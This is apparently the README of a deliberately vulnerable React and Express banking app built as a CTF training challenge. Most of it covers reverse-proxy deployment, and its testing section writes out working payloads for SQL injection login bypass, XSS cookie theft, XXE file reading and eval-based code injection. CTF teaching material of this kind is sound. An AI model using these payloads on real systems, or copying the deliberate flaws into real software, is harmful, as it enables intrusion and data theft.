# Synthwave Credit Union - CTF Challenge

A fully functional React-based banking application with 6 embedded web vulnerabilities, designed as a Capture The Flag (CTF) challenge. Features a stunning synthwave-themed UI and demonstrates how to build containerized CTF challenges compatible with reverse proxy deployments.

![Synthwave Banking Theme](https://img.shields.io/badge/Theme-Synthwave-ff00ff)
![Vulnerabilities](https://img.shields.io/badge/Vulnerabilities-6-red)
![Tech Stack](https://img.shields.io/badge/Stack-React%20%2B%20Express-blue)

## 🎯 Challenge Overview

**Difficulty**: Beginner to Intermediate
**Category**: Web Security
**Flags**: 6
**Tech Stack**: React, Express, TypeScript, Session-based Auth

Players must exploit common web vulnerabilities to capture 6 flags:
1. **IDOR** (Insecure Direct Object Reference)
2. **Authentication Bypass**
3. **SQL Injection**
4. **XSS** (Cross-Site Scripting)
5. **XXE** (XML External Entity)
6. **Insecure Deserialization**

## 🏗️ Architecture

### Frontend
- **React 19** with TypeScript
- **Wouter** for client-side routing (lightweight alternative to React Router)
- **TanStack Query** for server state management
- **Tailwind CSS** with custom synthwave theme
- **shadcn/ui** components

### Backend
- **Express.js** with TypeScript
- **In-memory storage** (no database required)
- **Session-based authentication** with MemoryStore
- **RESTful API** with intentional vulnerabilities

### Key Features
- Fully functional banking demo (login, transfers, account management)
- BASE_PATH support for reverse proxy deployments
- No external dependencies (runs standalone)
- Production-ready Docker container

## 🚀 Quick Start

### Local Development

```bash
# Install dependencies
npm install

# Run development server
npm run dev
```

Visit `http://localhost:5000` and login with:
- Username: `john` / Password: `password123`
- Username: `admin` / Password: `admin123`

### Docker Deployment

```bash
# Build image
docker build -t synthwave-cu:latest .

# Run at root path
docker run -p 3000:5000 synthwave-cu:latest

# Run behind reverse proxy at subpath
docker run -p 3000:5000 -e BASE_PATH=/container/8 synthwave-cu:latest
```

## 📝 Building CTF Challenges for RaptorsCTF Platform

This application demonstrates best practices for building CTF challenges that work with the RaptorsCTF platform's reverse proxy architecture.

### Critical Requirements

#### 1. BASE_PATH Environment Variable

Your application MUST support the `BASE_PATH` environment variable to work correctly when deployed at subpaths like `/container/{id}/`.

**Server-Side Implementation:**

```typescript
const BASE_PATH = process.env.BASE_PATH || '';

// Use BASE_PATH in:
// 1. Session cookies
app.use(session({
  cookie: {
    path: BASE_PATH || '/',
  },
}));

// 2. Server redirects
res.redirect(`${BASE_PATH}/dashboard`);

// 3. Cookie clearing
res.clearCookie('session', { path: BASE_PATH || '/' });
```

**Client-Side Implementation:**

```typescript
// 1. Inject BASE_PATH in HTML (done at build time or runtime)
window.BASE_PATH = '%BASE_PATH%'; // Replaced by server

// 2. Configure router with base path
import { Router } from "wouter";

function App() {
  const basePath = window.BASE_PATH || '';

  return (
    <Router base={basePath}>
      {/* routes */}
    </Router>
  );
}
```

#### 2. Relative URLs Throughout

**Use relative URLs for all internal navigation:**

```tsx
// ✅ CORRECT - Relative path
<Link href="dashboard">Dashboard</Link>
<Link href="profile">Profile</Link>

// ❌ INCORRECT - Absolute path (breaks at subpaths)
<Link href="/dashboard">Dashboard</Link>
```

**Use relative URLs for API calls:**

```typescript
// ✅ CORRECT - Relative URL
fetch('/api/login', { method: 'POST', body: ... })

// Works at both:
// - http://localhost:5000/api/login
// - https://ctf.example.com/container/8/api/login
```

#### 3. Static Asset Handling

All static assets (CSS, images, JavaScript) must use relative paths or be served correctly with BASE_PATH awareness.

**In production builds**, ensure your build tool injects BASE_PATH:

```typescript
// server/static.ts
export function serveStatic(app: Express) {
  const BASE_PATH = process.env.BASE_PATH || '';

  // Inject BASE_PATH into HTML
  app.get('*', (req, res, next) => {
    if (req.path.endsWith('.html') || req.accepts('html')) {
      let html = fs.readFileSync(htmlPath, 'utf-8');
      html = html.replace(/%BASE_PATH%/g, BASE_PATH);
      res.send(html);
    } else {
      next();
    }
  });
}
```

### Nginx Reverse Proxy Behavior

The RaptorsCTF platform uses nginx to reverse proxy containers. Understanding this is crucial:

```nginx
# Request: https://ctf.example.com/container/8/dashboard
# Nginx strips /container/8 and forwards: /dashboard to your app
# Your app sees: /dashboard

# This is why BASE_PATH is needed:
# - Browser sees: /container/8/dashboard
# - Your app sees: /dashboard
# - BASE_PATH bridges the gap
```

**The platform's nginx configuration:**
1. Strips the `/container/{id}` prefix before forwarding
2. Injects `<base href="/container/{id}/">` into HTML (if you want to rely on this)
3. Routes traffic to your container's exposed port

**Two approaches:**

**Approach A: Use BASE_PATH env var** (recommended, used in this app)
- Platform injects `BASE_PATH=/container/{id}` environment variable
- Your app uses it for cookies, redirects, and client routing
- More explicit and reliable

**Approach B: Rely on nginx base tag injection**
- Nginx injects `<base>` tag into HTML responses
- Browser resolves all relative URLs using the base tag
- Less reliable, harder to debug

We recommend Approach A (BASE_PATH env var).

### Session Cookie Configuration

**Critical**: Session cookies must be scoped to BASE_PATH:

```typescript
app.use(session({
  cookie: {
    path: BASE_PATH || '/',  // MUST include BASE_PATH
    httpOnly: true,          // Set false only if needed for CTF (XSS challenge)
    secure: false,           // Use true in production with HTTPS
    maxAge: 24 * 60 * 60 * 1000,
  },
}));
```

**Why this matters:**
- Cookie at path `/` won't be sent to `/container/8/api/login`
- Cookie at path `/container/8/` works correctly

### Testing Your CTF Challenge

**Test at root path:**
```bash
docker run -p 3000:5000 your-challenge:latest
curl http://localhost:3000/api/login
```

**Test at subpath (simulating platform deployment):**
```bash
docker run -p 3000:5000 -e BASE_PATH=/container/test your-challenge:latest

# Should work:
curl http://localhost:3000/api/login
# Login page should load at:
open http://localhost:3000/
```

**Test checklist:**
- [ ] Login works
- [ ] Dashboard loads after login
- [ ] Navigation links work
- [ ] Form submissions work
- [ ] API calls succeed
- [ ] Logout clears session
- [ ] All paths work at both `/` and `/container/X/`

### Common Pitfalls

❌ **Hardcoded absolute paths**
```tsx
<Link href="/login">Login</Link>  // Breaks at /container/8/
```

✅ **Use relative paths**
```tsx
<Link href="login">Login</Link>   // Works everywhere
```

---

❌ **Redirects without BASE_PATH**
```typescript
res.redirect('/dashboard');  // Goes to root, not container
```

✅ **Include BASE_PATH**
```typescript
res.redirect(`${BASE_PATH}/dashboard`);
```

---

❌ **Cookies without path**
```typescript
res.cookie('session', data);  // Defaults to '/'
```

✅ **Specify path with BASE_PATH**
```typescript
res.cookie('session', data, { path: BASE_PATH || '/' });
```

---

❌ **Client-side routing without base**
```tsx
<Router>  // Routes from '/'
```

✅ **Configure base path**
```tsx
<Router base={window.BASE_PATH || ''}>
```

## 🐳 Dockerfile Best Practices

Your Dockerfile should:

1. **Use multi-stage builds** for smaller images
2. **Install only production dependencies** in final stage
3. **Run as non-root user** for security
4. **Expose the correct port** (default: 5000)
5. **Support BASE_PATH injection** at runtime

Example (see our `Dockerfile` for full implementation):

```dockerfile
FROM node:20-alpine AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build

FROM node:20-alpine
WORKDIR /app
COPY --from=builder /app/dist ./dist
COPY --from=builder /app/package*.json ./
RUN npm ci --only=production
EXPOSE 5000
CMD ["node", "dist/index.cjs"]
```

## 🔒 Security Considerations

### Intentional Vulnerabilities

This application contains **intentional** security vulnerabilities for educational purposes:

1. **SQL Injection**: Login endpoint uses string concatenation
2. **IDOR**: Account endpoint lacks authorization checks
3. **XSS**: Profile bio rendered without sanitization
4. **XXE**: XML parser without entity protection
5. **Auth Bypass**: Admin check relies on session data
6. **Deserialization**: Preferences endpoint uses eval()

### Safe Deployment

⚠️ **Never deploy this application in production**

This is a CTF challenge with intentional vulnerabilities. It should only be deployed:
- In isolated CTF environments
- Behind proper network isolation
- With monitoring and access controls
- For educational purposes only

## 📚 Project Structure

```
synthwave-bank/
├── client/                 # React frontend
│   ├── src/
│   │   ├── components/    # Reusable UI components
│   │   ├── lib/          # Auth context, API client
│   │   ├── pages/        # Page components
│   │   └── App.tsx       # Root component with routing
│   └── index.html        # HTML entry point
├── server/                # Express backend
│   ├── index.ts          # Server setup with session
│   ├── routes.ts         # API endpoints (with vulnerabilities)
│   ├── storage.ts        # In-memory data store
│   ├── static.ts         # Static file serving with BASE_PATH
│   └── flag.txt          # XXE flag file
├── shared/               # Shared TypeScript types
│   └── schema.ts         # Database schema and types
├── Dockerfile            # Production container build
├── package.json          # Dependencies and scripts
└── README.md            # This file
```

## 🎨 Customization

### Changing the Theme

The synthwave theme is defined in `client/src/index.css` using CSS custom properties:

```css
:root {
  --primary: #ff00ff;      /* Magenta */
  --secondary: #00ffff;    /* Cyan */
  --accent: #ffff00;       /* Yellow */
  --background: #0a0a0a;   /* Near black */
}
```

### Adding More Vulnerabilities

To add a new vulnerability:

1. **Add flag to server/routes.ts:**
```typescript
const FLAGS = {
  // ...existing flags
  newVuln: "Raptor{flag7_new_vulnerability}",
};
```

2. **Create vulnerable endpoint:**
```typescript
app.post("/api/vulnerable-endpoint", (req, res) => {
  // Intentionally vulnerable code
  res.json({ flag: FLAGS.newVuln });
});
```

3. **Create UI page** in `client/src/pages/`

4. **Add route** to `client/src/App.tsx`

### Customizing Seed Data

Edit `server/storage.ts` to change initial users, accounts, and balances:

```typescript
private seedData() {
  const admin: User = {
    id: 1,
    username: "admin",
    password: "admin123",
    email: "your-flag-here",
    role: "admin",
    balance: 999999,
  };
  // ...more users
}
```

## 🧪 Testing Vulnerabilities

### 1. IDOR (Insecure Direct Object Reference)

```bash
# Login as john
curl -c cookies.txt -X POST http://localhost:5000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"john","password":"password123"}'

# Access admin's account (ID: 1) - IDOR!
curl -b cookies.txt http://localhost:5000/api/account/1
```

**Flag location**: Account number field

### 2. Authentication Bypass

```bash
# Login as john
# Modify session cookie to change role from "user" to "admin"
# Access /api/admin endpoint
# Flag will be returned if role mismatch is detected
```

### 3. SQL Injection

```bash
# Bypass authentication with SQL comment
curl -X POST http://localhost:5000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' --","password":"anything"}'
```

**Flag location**: Admin's email field (visible after login)

### 4. XSS (Cross-Site Scripting)

```bash
# Set profile bio to malicious script
curl -b cookies.txt -X POST http://localhost:5000/api/profile \
  -H "Content-Type: application/json" \
  -d '{"bio":"<script>alert(document.cookie)</script>"}'

# Visit /profile to trigger XSS
# Steal admin_session cookie which contains the flag
```

### 5. XXE (XML External Entity)

```bash
# Send XML with external entity reference
curl -b cookies.txt -X POST http://localhost:5000/api/transfer/xml \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE transfer [<!ENTITY xxe SYSTEM "file:///app/flag.txt">]>
<transfer><amount>&xxe;</amount></transfer>'
```

**Flag location**: `/app/flag.txt` file

### 6. Insecure Deserialization

```bash
# Send constructor injection payload
curl -b cookies.txt -X POST http://localhost:5000/api/preferences \
  -H "Content-Type: application/json" \
  -d '{"preferences":"(function(){global.unlocked=true;return{}})()"}'
```

**Flag returned**: When `global.unlocked` is set via code execution

## 🤝 Contributing

This challenge is designed to be a reference implementation. Feel free to:

- Fork and customize for your own CTF events
- Report bugs or issues
- Suggest improvements to BASE_PATH handling
- Share exploitation techniques (in private, spoiler-free channels)

## 📄 License

MIT License - Free to use for educational purposes

## 🙏 Credits

- **Design**: Inspired by synthwave and vaporwave aesthetics
- **Tech Stack**: React, Express, TypeScript, Tailwind CSS
- **CTF Platform**: Built for RaptorsCTF platform compatibility

## 📞 Support

For questions about:
- **Platform integration**: See the "Building CTF Challenges" section above
- **Deployment issues**: Check BASE_PATH configuration
- **Vulnerabilities**: They're intentional! (But feel free to ask about exploitation)

---

**Built with 💜 for the CTF community**
